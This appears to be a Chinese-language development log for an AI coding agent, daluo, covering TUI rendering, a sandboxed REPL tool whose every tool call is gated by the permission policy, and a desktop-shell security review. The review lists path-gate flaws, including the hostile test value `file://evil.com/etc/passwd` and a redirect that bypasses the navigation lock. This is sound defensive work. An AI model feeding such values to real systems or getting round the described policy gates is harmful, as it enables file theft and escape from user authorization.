  （改成 `slice()` 也绿）→ 改 `toBe`；`plainLines` 跨逻辑行边界**无判据** → 补；
  `mdBlockLines` **空行**少 push 会让位图整体错位而长度仍相等（静默降级）→ 补「两段落 + 空行」用例；
  **AC-5 假绿**：文件里那条 `[AC-5]` 其实是 `spec/tui.md` 的三击选行 → 给「不给位图零回归」补上真标签。

**判据**：`packages/cli/test/tui-render-layer.test.ts` **21 条**（位图本身 / 哨兵不外泄 / 同长同源 /
四条代价各一条反向用例 / 缓存一致 / **接线源码级断言**）+ `tui-selection.test.ts` 里那两条「已知近似」
改写成「**给了位图就不再发生**」并保留「不给位图的旧行为」（老调用方零回归）。
**变异验证 8 处**：位图不传（回落近似）· markdown 不剥哨兵 · **长代码行标续** · 位图恒 false→true…
逐个变红后还原（其中「表格标续」实测是**等价变异**——表格那条兜底折行在实帧里折不动，不产生哨兵，
如实记在这里而不是假装钉住）。

**为什么先只写 spec**：阶段 2 原本被写成「换掉 ink 渲染层」，那是 1000+ 行重写。两轮评审后收敛成一个
**小得多的刀**：`spec/tui-render-layer.md` 主张做 **A（折行位图）**、**不做 B（自研单元格渲染）**，
并写死了 B 的触发条件。

**评审把我打回两次，改的都是我的错判**：

- 第 1 轮 **2 个 P0**：①我把落点写成「形状变更只在 `screen.ts` 内部」——**错**，`markdown.ts` 的 `this.折`
  是全部 markdown 行的折行入口，provenance 在它 `join('\n')` 那一步就丢了；②没定义「哪些折算软换行」
  ——代码框/表格行按二元位图合并会**把边框拼进句子**，那是拿一个 bug 换另一个。
- 第 2 轮 **2 个 P0 + 7 个 P1**：①哨兵假设「在行首」在引用/代码框/`#窄渲` 嵌套前缀下**失效** →
  规则改成「**行内任意位置出现哨兵即为续行**」；②我说「选甲会改缓存键」是**错前提**（键不变、变的是值），
  真约束是 `Renderer<string>` 的既有签名；③我枚举的「8 处/9 处」计数**不可复现** → 改成给出
  `grep` 口径、不列数；④AC-1 第三句不可测（`折行` 不认 `\n`）→ 下沉到 `bodyLines` 层；⑤AC-7 用
  `renderLines` 测哨兵是**空测**（不给宽、永不折）→ 改测带宽路径；⑥落地顺序漏了 `welcome.ts` /
  `streamTail` / 旁白空行；⑦AC-8 漏了**工具卡正文**（真正会被拼的等宽块）；⑧「不做 B」段里还留着
  「只有按格选中是 A 给不了的」自相矛盾句；⑨工作量口径离谱（说「小」）→ 改成「6 文件 300–400 行」，
  并指出**位图可由折行结果的行数直接得出**，不必给折行函数加一对「带图」重载。

**这一刀做完了什么 / 没做什么**：spec 定稿（`proposed`），**代码未动**。按 `CLAUDE.md` 的 D-01 纪律，
这份 spec **不单独长期留在仓里**：实现那一刀把 spec + 判据（`packages/cli/test/tui-render-layer.test.ts`
新增 + 改写 `tui-selection.test.ts` 里那四条「已知代价」用例）+ `check:spec-scenarios` 清单项**同一次提交**。

---

## 2. P0

### `R-01` REPL / Code Mode ✅ 第一版已完成（2026-11-26）

**为什么**：用户两天实测（wave）**省 token、更快**，机制上说得通：现在每一步工具调用都是
「一次 LLM 往返 + 一整段结果正文进上下文」；REPL 让模型写**一个脚本**，脚本里顺序/并发调多个工具、
**只把最终结论带回上下文**（中间结果留在脚本进程里）。大罗现在只有 `bash` / `terminal` 两个执行面，
没有「用代码编排工具」的那一层。

**必须先答的问题（答不清就不做）**：

1. **与 steps 的关系**：REPL 是**工具**（`Tool`），不是 step —— 调度器一行不改。若它需要新调度语义，
   说明设计错了（`CLAUDE.md` 红线：分支是 step，不是 if）。
2. **沙箱**：wave/CC 都是**同进程 `node:vm`** + 往源码注入步数计数器 + wall-clock 超时；禁
   `child_process` / `worker_threads` / `require` / 宿主全局。大罗照这个形态做（不引第二个运行时）。
   wave 的限量参考：**并发超 8 拒绝**、**调用上限 50000 步**。
3. **权限**：脚本内每次工具调用**必须逐次过 policy**（否则等于给模型一条绕过授权面的后门）；
   脚本用到的工具名必须在**本轮声明集合**里（wave #3089 做的就是这件事）。**不参战的例外**：
   脚本内的 `tools.X(...)` 由沙箱上下文剥离声明集合来豁免 —— 这条豁免要不要抄，得先想清信任边界。
4. **结果契约**：显式围栏（`<repl-output>`）+ 超限截断 / 落盘可 `Read`；`console` 输出与返回值分工。

**判据（方向）**：① 脚本里连调 3 个只读工具 ⇒ **LLM 往返只有 1 次**（真 mock LLM 计数）；
② 脚本内变量跨**同一会话的两次调用**存活；③ `while(true)` 被步数计数器在 N 步内停住并给可读错误；
④ 脚本内越权调用（越界写 / 凭据读）仍被 policy 拒；⑤ 未在声明集合里的工具名 ⇒ 不执行且回 error 结果；
⑥ 结果超限 ⇒ 落盘 + 给可 `read` 的路径（不是静默截断）。

**成本**：大（估 1–2 周）。**先出一份 spec**（含「不做」清单：不做 worker/子进程隔离、不做跨会话持久上下文、
不做 mods 那种二次模块加载）。

**spec 已出（2026-11-26，经 4 轮独立审查改到自洽）：`spec/repl-tool.md`**（10 条决策 + 12 条判据 + 修订记录）。
四个问题都已裁定：① 它是**工具**（调度器一行不改，
摘掉它一切照旧）；② 沙箱 = **同进程 `node:vm` + 源码注入步数计数器 + 同步超时**，不引第二个运行时；
③ 脚本内**每次**调用都走同一个 dispatch（policy / guardian 一个不少），工具名必须在**本轮声明集合**里；
④ 结果用**显式围栏** + 超限落盘可读 + 失败如实（第几行 + 部分输出）。另有 5 条「不做」与 2 条边界
（**同进程 vm 不是安全边界**——它防误伤与死循环，不是防恶意代码；收益依赖模型会不会写脚本，简单任务可能更贵）。

**拍板（2026-11-26）**：① 缺省 **off**（`DALUO_REPL=1` 才开）；② 第一版只读四件。

**落地**：`packages/core/src/agent/tools/repl.ts`（`runReplScript` / `renderReplResult` / `createReplTool`）+
`repl-session.ts`（会话级 vm，LRU 64）+ `repl-register.ts`（缺省关的装配策略）+
`tool-dispatch.ts` 的 `replScoped` 注入缝（内层走**同一个** `executeCall`，**不传 `onIntent`**）+
`policy.ts` 的档位第二道（非 `danger-full` 直接 deny）。

- 判据：`repl-tool.test.ts` **26 条** + `repl-wiring.test.ts` **3 条**：一脚本三次工具只有一份结果且中间正文不入正文 /
  跨调用只走 `state`（`var` 不跨）· 同步死循环被分片超时收掉 · 异步挂起被墙钟收掉 · 步数预算 · 并发上限拒绝 ·
  未声明工具名给可读错误并指路 · 交集为空 fail loud · **执行器缺失 fail loud** · 失败也带 trace ·
  **错误行号是用户脚本的行**（wrapper 减 1）· console 上限与截断标注 · `process`/`require` 不可见 ·
  会话隔离与 LRU 淘汰 · `readOnly:false` 与描述里的「不是沙箱」· **内层真的走 `tools/pre-execute`（合成 id `c1#repl1`）** ·
  **同会话 state 共享、跨会话隔离（在 dispatch 注入面上验）** · 中止信号在每个内层调用点生效 · **档位第二道三档**。
- **变异验证 8 处**：内层不抓 `executeCall`（绕过 policy）/ 会话 state 共享一份 / 执行器缺失不报错 /
  声明集合不过滤 / 并发不设上限 / 不检查 signal / 档位第二道删掉 —— 逐个变红后还原。
- **如实记的缺口**（明确的范围外，不是留口）：①写类工具不进脚本（要先补内层事件契约）；②`--resume` 后变量丢失
  **不报错**（拿到空 `state`、读旧变量得 `undefined`）——判定「resume 之后第一次」要持久化标记，而那本身就是
  第二真相，与原则 1 相抵；③`declared` 用的是注册表快照（plan 收窄那层由 policy 兜）；④**`await` 之后的续体
  不受 vm 超时保护**（续体里纯同步死循环会阻塞进程），墙钟只能收「永不 settle」。
- **第一轮 Claude Code 独立审查 3 个 P0 + 5 个 P1**：P0 = ①档位判定读了 `config.profile` 静态快照（`/danger off`
  后仍能跑任意 JS）→ 改 `getProfile()`；②装配面根本没有第一道（spec 里那句话是假的）→ `maybeRegisterRepl` 读档过滤，
  并如实记「runner 只能读启动时的档，权威判定在 policy」；③**熔断口径是假的**（`await` 续体不受保护）→
  按实际改写 spec 与判据，不再声称能拦住续体死循环。P1 = 行号映射按实际包装算（不是一律 -1）、
  墙钟定时器在 `finally` 清、`renderReplResult` 序列化失败降级、spec 里「async 函数体 / 副本防逃逸」两处与实现相反、
  `--resume` 的断言与实现相反（已按实际删改）。
- **第二轮审查 5 个 P1**：①墙钟把「等人批」算进去（→ 在飞时冻结计费时钟 + 返回后扣掉，判据用 400ms 慢工具验）；
  ②`await` 续体与微任务饥饿漏网（→ spec 如实写成边界，不再声称兜住）；③递归/嵌套与注册期档位闸无判据
  （→ 补「名单里没有 `repl`/编排类」与「非全权档不注册」两条，改坏即红）；④`DALUO_REPL_TIMEOUT_MS` 是空承诺
  （→ 真接上 + 登记旋钮 + 坏值按缺省）；⑤会话删除不清理 vm（→ 键改成**日志绝对路径**，`/sessions/delete`
  两条路由调 `释放Repl会话`）。

### `U-01` TUI 拖选**看得见**、复制**静默** ✅ 已完成（2026-11-26）

**用户实机反馈（原话）**：「我现在选中文字，还是没有选中态，然后多次点击 tui，就会出现，这种东西我们不需要有，
我们是完全对齐 claudecode 和 codex 的 tui，这种不该有的文字不需要有，而且我想的是选中，而不是复制。」
（截图里是七行 `已复制 17 字（pbcopy）`。）

**两个真问题**：

1. **根因是上报模式**：刀49 开的是 `1000h`（只报按下/松开/滚轮），**拖动过程中的移动事件收不到** ⇒ 焦永远不动
   ⇒ 选区恒零宽 ⇒ 屏上**从来不会出现高亮**。而双击是「两个按下事件」，于是唯一可见的结果就是那串复制回执。
   → 改成 `1002h`（button-event tracking），并保留**关掉旧 `1000`** 的序列（升级前它可能还开着）。
2. **把「复制」当成了反馈**：成功复制往消息区 push 一条「已复制 N 字」。用户要的是看得见的选中。
   → 成功**一律静默**（只有失败才回执：「以为复制了其实没有」比噪声更糟）；**松开后选区留着**（高亮来源）；
   `Esc` 取消；点消息区外也清。

**落法**：`selection.ts` 拆出**纯状态机** `处置鼠标({前,鼠,点,取行,现在}) → {态, 复制?}`（可直测，不必起 React），
hook 退化为「状态 + 副作用（写剪贴板）」；`mouse.ts` 换 `1002`；`app.ts` 的 `Esc` **先**取消选中；
帮助面板那行文案改成「松开后仍高亮，Esc 取消」。

**判据**：`tui-selection.test.ts` **23 条**（新增状态机 4 条：松开后选区仍在 + 给出复制目标 / 单击零宽不算选区 /
双击保留选区 / 点区外清选区）+ `tui-mouse.test.ts` 开关序列（断言含 `1002h`、**不含** `1000h`）+
`tui-interactive-e2e.test.ts` 两处真 pty 断言（`?1002h` 真出现在字节流里）。

**变异验证 3 处**（逐个变红后还原）：①松开时「保留选区」改回 `选区: null` ⇒ 红；②`开鼠标` 改回 `1000h` ⇒
单测 + 真 pty 都红；③成功也回执（`复制回执` 成功时返回一句话）⇒ 红（把口径抽成纯函数 `复制回执` 就是为了让它可测——
第一版写在 hook 的 `.then` 里，那段没有判据）。

### `U-14` TUI 默认内联渲染（刀95）　✅ 已完成（2026-11-27）

**为什么**：用户实机并排对比 Claude Code，指出两件事——(1) 启动 `daluo` 后「之前上层的内容被清掉了」；
(2) 对话贴在屏幕底端、上面一片空白。前者是刀7 的 alt screen（`tui.ts` 的 `alternateScreen: true`），
后者是刀23/刀27 的钉底 + 下沿对齐。两条都是设计选择；对齐 Claude Code 的观感要换渲染模型。

**做了什么**：

- 新增 `packages/cli/src/tui/inline.ts`：定稿前缀（第一条 `running` 之前）/ 静态块（条目之间恰一行空隙）/
  活动区（running 条目 + 流式尾）/ 开窗（只留最后 N 行）/ `<Static>` 与动态区的 React 树。
- `screen.ts` 导出 `entryLines`（与消息区同一份画法 + 条目级缓存）。
- `app.ts`：默认内联渲染分支（表头与已定稿历史进 `<Static>`，动态区只画还在变的部分）；
  `静态世代` 在换会话 / `/clear` 时重挂载静态区；内联下关掉鼠标上报、滚轮、拖选、`Ctrl+F`、`PgUp/PgDn`
  自管滚动（`Ctrl+F` 只提示一次「要屏内搜索用 --fullscreen」）；滚动读数只在全屏出现。
- `tui.ts`：`alternateScreen: 全屏`；`--fullscreen` 保留全屏那一档；`run.ts` 支持裸命令 `daluo --fullscreen`
  （未知选项仍报错）；`help-text.ts` 补用法。

**怎么验证**：

- `tui-inline.test.ts` **10 条**（AC-6…AC-9：前缀 / 静态块 / 活动区 / 开窗）。
- `tui-inline-e2e.test.ts` **3 条真 pty + `@xterm/headless` 屏幕模型**（AC-10/AC-11）：
  默认字节流**无** `\x1b[?1049h`、启动前 `BEFORE-MARK` 仍在 scrollback、对话按 `BEFORE-MARK → ❯ 你好 → 干完了`
  自上而下；`--fullscreen` 仍发 `1049h`；40 行长回复在 30 行终端里每行只出现一次（`buffer.length=58/baseY=28`）。
- 现有 `tui-interactive-e2e.test.ts` 的 harness 显式带 `--fullscreen`（那 60+ 条量的是全屏那套版式），
  继续为保留模式守门；TUI 单测 52 文件 / 886 条全绿。

**如实记的取舍**：内联模式没有屏内搜索 / 拖选 / 自管滚动（历史写出后不可重画）；表头只印一次；
`/clear` 擦不掉终端 scrollback；`/resume` 重新开一段而不是拼在上一个会话后面。详见 `spec/tui.md` 刀95 节。


### `D-08` 第 1 轮：后台在场感 ✅（2026-11-27）

托盘常驻 + 原生通知 + Dock 徽标 + 关窗=隐藏（配 `activate` 叫回）。

**判定抽成纯函数**（`attention.ts` / `close-policy.ts`，14 条判据）：空闲挂 `0` 徽标、前台弹通知、
对已完成的反复通知——这三处错法都不是 Electron API 的问题，而是判定问题。

**数据源是服务端**（`/tasks`、`/runs?status=running`、`/sessions` 的 `waiting`），1.5s 轮询而不是解析 SSE
（主进程解析 SSE 要多一套状态机，而这三条都是有界小响应）。取舍写进 spec 决策 12。

**真机证据**（`npm run desktop:smoke`）：
```
{"托盘":true,"托盘标题":"大罗","现场样本":{"在跑回合":0,"等审批":0,"任务数":0}}
```
说明托盘建成了、取数管道通（返回了结构正确的小响应，而不是抛异常）。

**未真机验证的两条（如实记）**：① 通知**实际弹出**需要系统通知授权且窗口不在前台，冒烟里造不出来；
② Dock 徽标的数字渲染要肉眼看。这两条的判定逻辑有判据，**接线**只有代码可读 —— 下次带用户实机会补。

**顺带纠正一条旧判断**：我原以为「第二次启动是静默退出」，读代码发现 `second-instance` 里**已经**
restore + focus。所以这一项不是重做，而是**确认**（且现在有 `activate` 兜住「关窗后点 Dock」）。

### `U-32` 桌面壳对抗审查 ⬜

**为什么**：`spec/adversarial-log.json` 里 `desktop` 出现 **0** 次 —— 桌面壳有 70 条判据，但**全是我自己写的**。
这碰的恰好是最需要独立视角的面：`will-navigate` 导航锁、`setWindowOpenHandler`、IPC 发送方校验（`可信调用`）、
路径闸（`可揭示`：`..` 逃逸 / `/repo2` 前缀相似）、`sandbox: true` 下的 preload 面（新增的 `pathForFile` / `拖入路径`）。

**打法**（同 `U-29`/`U-30`）：Claude Code 一轮真实探针挑错 → 修真缺陷 → 每条判据做变异 → 台账加 `U-32`（`rounds:1`）。

**验收**：台账条目存在且 `rounds ≥ 1`；修复项各带能变红的判据；真机冒烟仍绿。

### `U-32` 桌面壳对抗审查 ✅（2026-11-27）

**结论一句话**：纯函数层判据像样，**接线层几乎裸奔** —— `main.ts` 634 行没有一行被 vitest 覆盖，
审查者实测「把 `will-navigate` + `setWindowOpenHandler` 整段删掉，**70 条判据仍然全绿**」。

**3 条 P1**：
1. **关窗确认用裸 `Request`（没有 Host）⇒ 403 ⇒ 当作"没在跑"**，且后台任务恒写 0 ⇒
   有 bash 在跑也不问一句。改用 `内部请求()` + 真算 `/tasks` 里 running 的数量。
2. **轮询失败伪装成空闲**：任一端点失败就用 `undefined → 0/[]` 顶替，还把失败写进 `上一刻` ⇒
   下一轮"发现"所有任务都完成、弹一串通知。改成 `本轮结论()` 纯判定：**任一条失败就整轮放弃**。
3. **规格明写而实现没有**：只挂 `will-navigate` 没挂 `will-redirect`（302 可绕导航锁）·
   `可信调用` 不查顶层 frame · 开着 `corsEnabled`。

**8 条 P2**（同批修）：`app://daluo:8080` 被当自己人（端口没比）· 路径闸不解析软链真身 ·
`file://evil.com/etc/passwd` 被当本地路径 · preload 的 `daluo:open-path` 是**死通道**（没 handler）·
`--desktop-smoke` 可被普通用户传（会换 userData、另起单例锁）· 若干注释与实现不符。

**新增接线门** `scripts/check-desktop-wiring.ts`（进 `check` 链，棘轮 25 → 26）：
12 组接线点 + 5 条一票否决；`--fault` 注入 ⇒ exit 1；根不对 ⇒ exit 2。
**它的边界如实写进注释**：挡不住「挂错了」，只挡「整段没了」。

**变异 7/7 红**：失败当空闲 · 关窗后台恒 0 · 端口不比 · 子 frame 也信 · 软链真身不判 ·
`file://host` 也收 · 接线门 `--fault` 失效。

**审查者还指出一条我没在本轮做完的**：冒烟只断言 5 条（`接口状态`/`托盘`/`现场样本` 只打印不断言）⇒
决策 15 说的「四条端点 200」没有闸。已把 `现场结论` 打进冒烟输出，**断言留到下一项**.

### `D-13` 对齐清单事实收口 + 防漂闸 ⬜

**为什么**：`spec/web-desktop.md` 的「现状」列已有 **5 处过期**（写「缺」而代码里都有）：
`/sessions/rename`、`/sessions/fork`、`/queue`、`/personas`、`/refs`。这是 spec 与代码分叉 —— 本仓红线。

**做什么**：① 逐行核对重写「现状」列并标注核对日期；② 加一条防漂闸：清单里出现「缺」时，要求同一行
**能指到前置条件或反证**，指不到就降级为「未核实」（自然语言无法机检，但"是否给了依据"可以要求）。

**验收**：重写后的表里不再有「写缺其实有」的行；闸有「塞一条无依据的缺 ⇒ 变红」记录。

### `D-13` 对齐清单事实收口 ✅（2026-11-27）

**核对结果**：`spec/web-desktop.md` 的 50 行「现状」里，**几乎所有「缺」都过期**。
批量核实（29 个服务端端点 + 13 个前端组件）后：**全都在**。

| 表里写 | 实际 |
|---|---|
| 会话改名 · 缺 | `POST /sessions/rename` |
| 会话分叉 · 缺 | `POST /sessions/fork` |
| 输入队列与 steer · 缺 | `/queue` + `QueueDock.tsx` |
| Agent 预设 · 缺 | `/personas` |
| `@` 引用 · 缺 | `/refs` + `composerMentions.ts` |
| 右侧文件树 · 缺 | `/files` + `FilesTab.tsx` |
| 会话日志导出 | `/sessions/export` |
| 设置体系 · 缺 | `/settings` + `SettingsPage.tsx` |

**重写规则**（每行只允许三种形态）：`已有：<证据>` / `缺（前置：…）` / `未核实：…`。
50 行全部改完，其中仍标「缺」的只有 3 条（历史分页、定时提醒、交付物行、Open In），**每条都带前置条件**。

**新增防漂闸** `scripts/check-desktop-parity.ts`（进 `check` 链，棘轮 **26 → 27**）：
① 每条现状必须带依据（裸写「缺」⇒ 红）；② 「已有」点名的端点必须真存在于服务端源码（抓反向撒谎）。
机检不了的那一半（组件是否真承担职责）如实写进注释：**闸只把「写清楚」变成动作**。

**判据 7 条**（`[AC-31]`）：自检三种坏样本 · 裸缺 · 幽灵端点 · `缺（前置）`与`未核实`也算有依据 ·
行数下限 · 端点 token 识别 · 三码分档（0 / 1 / 2）。

### `D-07b` 共享清理 helper（工程债）⚙️

**为什么**：`ENOTEMPTY` 是**一类**不是一个 —— 会起 `daluo` 子进程的测试在 `rm -r` 临时目录时，
子进程正在创建 `<cwd>/.daluo/`，撞上就是 `ENOTEMPTY`。全仓 **439 处** `rm(recursive)`，我按需修了 4 处
（`serve` / `session-setup` / `permission-mode` / `project-paths`）。

**做什么**：抽一个测试用 `清理目录()`（带 `maxRetries`），并把「起子进程的测试」改成用它；约定写进 `CLAUDE.md` 同级纪律。

**验收**：新 helper 有判据；至少 4 处已修点改用它；连跑 10 次相关测试无 `ENOTEMPTY`。

### `D-07b` 共享清理 helper 收 `ENOTEMPTY` 一类 ✅（2026-11-27）

**清点**：全仓 420 个测试文件递归删目录，其中 **72 个同时起子进程**（`child_process` / `node-pty` /
`spawn` / `startTui` / `startServeServer`）—— 只有这类会在「删的中途被写入」。

**做法**：
1. 共享 helper `packages/core/test/support/cleanup.ts`：`清理` / `清理同步` / `清理们`，
   带 `maxRetries: 8, retryDelay: 25`（8 × 25ms = 200ms 上限，够又不慢）。
2. **72 个高风险文件统一补重试参数**（47 个文件 67 处是这次改的，其余本来就有或已用重试）。
3. 闸 `check:test-cleanup`（进 `check` 链，棘轮 **27 → 28**）：这些文件里**每一处**递归删都必须带
   `maxRetries`，或用共享 `清理`；裸删**点名文件与那一次调用**。

**闸只查这一类**：不起子进程的测试不会在删的中途被写入，给它们加限制只是噪音。

**闸自己的两个坑（都留在注释里）**：
- 第一版**扫原文** ⇒ 注释里解释这件事的那句话 `` `rm(...recursive: true...)` `` 被当成真裸删，**闸抓到自己**。
  改用仓库既有的 `去注释` 先剥注释再判：**扫代码，不扫散文**。
- 在 `gate-registry.ts` 的注释里写通配包路径（`*` 加斜杠）**提前闭合了块注释** —— 本仓记过一次的老坑，
  这次又踩了一次（同一次提交里两处，都修了）。

**判据**：`[AC-32]` helper 5 条 + `[AC-33]` 闸 7 条（自检 / 裸删 / 带重试 / 用 helper /
不起进程放过 / 受检面缩水 / 三码分档）。

### `D-16` 定时提醒 ✅（2026-11-27）

**用户拍的边界**：到点**只提醒、不自动跑**。这条直接排除了最省事的做法 ——
把提醒写成 `inbox/queued`（那是「排给会话的用户输入」，投递后**模型会开跑一轮**，正是被否掉的）。

**落点**：服务端提醒表 `reminders.json`（与 `read-positions` 同档，不进事件日志）+ 四个端点
`GET/POST/DELETE /reminders`、`POST /reminders/ack`。**不存在「执行」端点**，判据钉着 404。

**错过只报一次**：过期未确认的仍然报（总比永远不提醒好），但**不按分钟补发**——补发一串就是噪声。

**判据 17 条**：核心 6（到点/错过一次/确认后不再/覆盖+排序/删除/坏输入当空表）·
端点 4（真起 server：未来不进 due · 过期进 due 且 ack 后消失 · 删与坏输入 400 · **执行端点 404**）·
提示条 4（文案/已过 N 分钟/空文本/跳过已确认）· **横幅渲染 3**（真渲染：画文案+「知道了」· **不许出现执行类按钮** · 没有就不画）。

### `D-17` 历史分页 + 滚动恢复 ✅（2026-11-27）

**先查**：分页其实已经有（前端 `visible` 回合窗口 + 「载入更早的 N 条」），**缺的是「记住读到哪儿」**。

**锚什么**：不锚像素滚动位置（渲染态 —— 字号/换行/图片高度一变就指到别的消息），
锚**露出多少个回合** + 窗口顶端 seq。代价如实记：回来落在那条回合的**起点**，不精确到行。

**存哪儿**：`read-positions.json`（服务端独立文件，**不是** `settings.json` —— 那是会被手改的配置，
混进 UI 状态会被覆盖）；**不进事件日志**（不参与 fold、不驱动决策，且随滚动一直变）。
上限 200 条，超了淘汰**最久没读**的。

**三段判据**：核心纯函数 6 条（归一/覆盖/淘汰/坏输入当空/往返）· 端点 4 条（真起 server：
`null` 语义 / 真落盘 / 覆盖 / 四种坏输入 400）· 前端纯函数 5 条（恢复夹取 / 锚点 / 节流 / 值没变不发）。

### `D-14` 交付物行（产品深度）⬜

**为什么**：每轮产出的文件现在只散在工具调用里，用户要自己翻。从**既有**工具调用派生一行「本轮产出了什么」，
不新增真相（原则 1：日志是唯一真相，派生不改真相）。

**前置**：`D-13` 收口后才有可靠的功能清单，避免又做一遍"表里说缺其实有"。

### `D-14` 交付物行 ✅（2026-11-27）

**先查再写，砍掉一半**：原计划「每轮产出文件从工具调用派生」——`write`/`edit` 那一半
**已经由回合末尾的 `TurnChangesCard` 覆盖**（服务端真快照 diff，是磁盘真相，比工具调用推更准，
连 `bash` 里造的文件都算得上）。所以**不重复统计**，否则同一屏两份口径必然漂。

**真缺口**：`send_file` 把文件交给用户，但只有**即时预览**，没有持久的「本轮交付了哪些」；
而交付一个**未修改**的文件时改动卡里根本没有它（没有 diff）——它恰恰是「这次活儿的产物」。

**交付**：`deliverables.ts`（只认 `send_file`、只算成功、去重、路径归一）+ `DeliverablesRow.tsx`
（`📦 本轮交付 N 个文件` + 可点文件名，走同一条预览通道）。

**判据两层**：派生层 6 条（`[AC-34]`）+ **渲染层 3 条**（`[AC-35]`，用 `react-dom/server` 真渲染）。
第二层是这一轮的自觉：纯函数判据管不到「组件有没有画」，与 `U-32` 审查指出的是同一类盲区。
**变异 7/7 红**（含「组件画整条路径」「没交付也画空行」两条渲染层变异）。

### C/D 的前置事实（2026-11-28 真跑探针，未开工）

C/D 等用户拍板，但**地基可以先摸**——这轮做了一个一次性真探针（同进程起两个 server，跑完即删），
逐项看两个 host 之间哪些状态会串：

| 项 | 结果 | 结论 |
|---|---|---|
| 工作区根 | A/B 各自不同 | ✅ 天然隔离（`activeRoot` 是工厂内 `let`） |
| `/tasks` | **A 起的后台任务 B 也看得见** | ❌ 真阻塞点：`backgroundRegistry()` 模块级单例（`background.ts:429-432`） |
| `/reminders` | A 1 条、B 0 条 | ✅ 按 `configDir` 分开 |
| 孤儿账本 | 按 `<cwd>/.daluo/processes.jsonl` 分桶 | ✅ 不同工作区天然分开 |

**C 的硬阻塞两条（都有实测）**：① A 起的后台任务 B 也看得见（registry 是进程级单例）；
② **关一个 host 会把全体后台任务停掉**（20s 任务在 `A.close()` 后变 `stopped`，仍在跑归 0）。
第 2 条更严重——关窗口 A 会杀掉窗口 B 正在跑的活，而且**选「共享可见」也躲不掉**。
根因同一个：记录里没有「哪个 host 起的」。修法主轴 = 给任务加归属，收尾只停自己的；
剩下「看不看得见」才是产品选择（分桶 / 共享展示）。

**D 的接缝**：页面是严格同源相对路径（`apiHttp.ts:4`），但桌面壳的重写**收敛在一处**
（`carrier.ts:15-16` 的 `内部主机` / `内部源`）⇒ 改成远端 + 认证头即可，不是散在几十个调用点。
代价：cookie 与跨源要一并解决，`/live`（SSE）也要带同一份凭据。

### `D-15` 网络安装的下载/更新面 ⛔

**为什么**：用户决定走网络安装、不买证书。那么「从哪儿下载」与「有新版本怎么知道」就落到我们头上。
**阻塞在渠道决策**（放哪个静态地址 / 是否要签名外的校验），代码本身不大。

### `D-21` Windows 支持 ⬜（用户 2026-11-28 立项）

用户原话：「6 也行，但是**后续还是要支持 windows 的**」。

**先说底座现状（我查过的，不是猜）**：

| 面 | 现状 | 缺口 |
|---|---|---|
| 工具面平台分支 | **已有**：`shell.ts` 用 `bash.exe`、`bash.ts` 对 Windows 出声「无 bash 快照」、`powershell` 工具带 win32 的 `.exe` 后缀与 `;` 分隔 PATH 处理、`process-group.ts` 有 win32 分支 | 只有**真机验证**一条 |
| 沙箱 | `SANDBOX_CHAINS.win32 = []`，且 `selectSandboxBackend` 会返回**显式说明**「Windows 无 OS 隔离…」（`P1-h`：缺口要在运行时可见） | 不是"要修"，是**要写清并在界面/`doctor` 上可见**（已做到，待真机确认） |
| pty | `node-pty` 的 prebuilds **有 win32** | 待真机 |
| 桌面产物 | `scripts/build-desktop.ts` **只出 macOS `.app`**（手工组装 Electron.app） | **主要工作量**：Windows 打包（未签名 ⇒ SmartScreen 提示）、图标、安装路径 |
| WSL | 原记为"不适用"，已改判：**是 `D-21` 的子项** | 有 Windows 桌面后，WSL 是「本机远端」最省事的形态（不用 sshd/隧道） |

**为什么这条不是"改几行"**：桌面端有 `will-navigate` 锁、`protocol.handle`、托盘、单实例、`persist:` 分区、
窗状态落盘 —— 这些在 Windows 上是**另一套 API 语义**（托盘图标、Dock 不存在、路径分隔符、`app.getPath` 差异）。
核心工具面能复用，**壳要单独过一遍**。

**验收底线（不许含糊）**：
1. 不签名的情况下**必须**明说 SmartScreen 会拦（与 macOS 那条"网络安装"的诚实一致）；
2. 沙箱缺口在 `doctor` / ask 文案里**可见**；
3. 至少：`daluo serve` + 桌面窗口起得来 + 一个真回合（bash/powershell + 读写文件）。

### `D-22` 基于 OpenClaudeDesktop 重做桌面端？⛔ 否决（2026-11-28 核查）

**问题**：用户给出 <https://github.com/oleyyu/OpenClaudeDesktop.git>，问能否基于它重新开发桌面端。

**查到的硬事实**（`git clone --depth 1` 后实测，仓库 370MB / 14420 文件）：

| 项 | 事实 |
|---|---|
| 许可证 | 顶层 `LICENSE` 是 **MIT**（作者自己的胶水） |
| 它是什么 | README 原话：「the components are **sliced out of the official app** by generators and run as they are, with a thin host layer that lets them drive other AI cores」 |
| 切片规模 | `next-4.16336.0/app/src/generated` = **103MB / 4651 个文件**（生成产物，非可维护源码） |
| 定位 | 「A 1:1 open-source recreation of **Claude Desktop**」——它复刻的是 Anthropic 的闭源应用 |
| 目录结构 | `old-2.31226.0` / `new-2.42304.0` / `next-4.16336.0` 是**三个版本的解包产物**，不是一条源码线 |

**否决理由（按分量排序）**：

1. **法律**：MIT 只能给作者自己写的部分授权。`app/src/generated` 那 103MB 是**从 Anthropic 的闭源应用里切出来的代码**——
   搬进 daluo 就是把别人的专有代码放进我们产品。这与「参考实现、自己写」是两件事：
   我们的红线允许**复刻产品层的行为**，不允许**再分发别人的产物**。
2. **架构对不上**：它的前提是「保留官方 UI，换内核适配器」。我们内核是自研 event-sourced + steps，
   不是 CLI 包装；对不上的地方不在适配层，而在「UI 假设的会话/工具模型」。
3. **它解决不了我们的缺口**：我们缺的是 Windows 产物、更新渠道、远程表单；
   它提供的是「Claude Desktop 的 UI 复刻」，而我们的 Web UI 已经有 **36 个组件**且与内核同源。
4. **维护面**：4651 个生成文件 + 每版都要重新切片，等于把上游的闭源变更变成我们的维护债。

**能正当借鉴的（想法，不是代码）**：
- 「薄宿主层 + 内核适配器」的分层 —— 我们已经用「`remote-host` 返回与本地 host **同形状**」做到了等价效果；
- 它对「无 Claude 账号、直连各家 provider」的产品定位，与我们一致（我们本来就不依赖账号体系）。

**如果将来真想要那套 UI**：可行的路是自己实现 + 只参考**行为**（截图/交互），不接触它的生成产物。


### 六项决定（2026-11-27 用户确认，开工前定）

| 编号 | 决定 | 影响 |
|---|---|---|
| C 多窗口 | **每窗口一份独立 host**（各自 workspace、各自 LSP/MCP） | 真能两窗口开两个项目；代价是内存/启动成本翻倍，孤儿收尸与日志锁要按 host 分开 |
| D 远程 | **远端跑完整 daluo server，本地只是客户端** | 与 wave-agent 一致；前置是认证 + 传输，且远端要装 daluo |
| A 定时提醒 | **只提醒，不自动跑** | 风险最低；「自动开一轮」明确不做（无人看守跑命令不可接受） |
| B 滚动恢复 | **存服务端设置** | 换机器/换载体都跟着走；代价是滚动要节流上报 |
